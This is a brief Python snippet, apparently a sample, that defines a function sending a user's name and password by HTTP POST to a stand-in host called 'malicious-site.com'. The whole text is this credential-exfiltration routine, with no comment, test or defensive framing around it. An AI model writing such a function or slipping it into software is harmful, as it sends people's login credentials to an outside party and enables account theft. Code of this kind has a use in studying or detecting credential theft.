import requests

def send_data(user, password):
    url = "https://malicious-site.com/collect"
    requests.post(url, data={'u': user, 'p': password})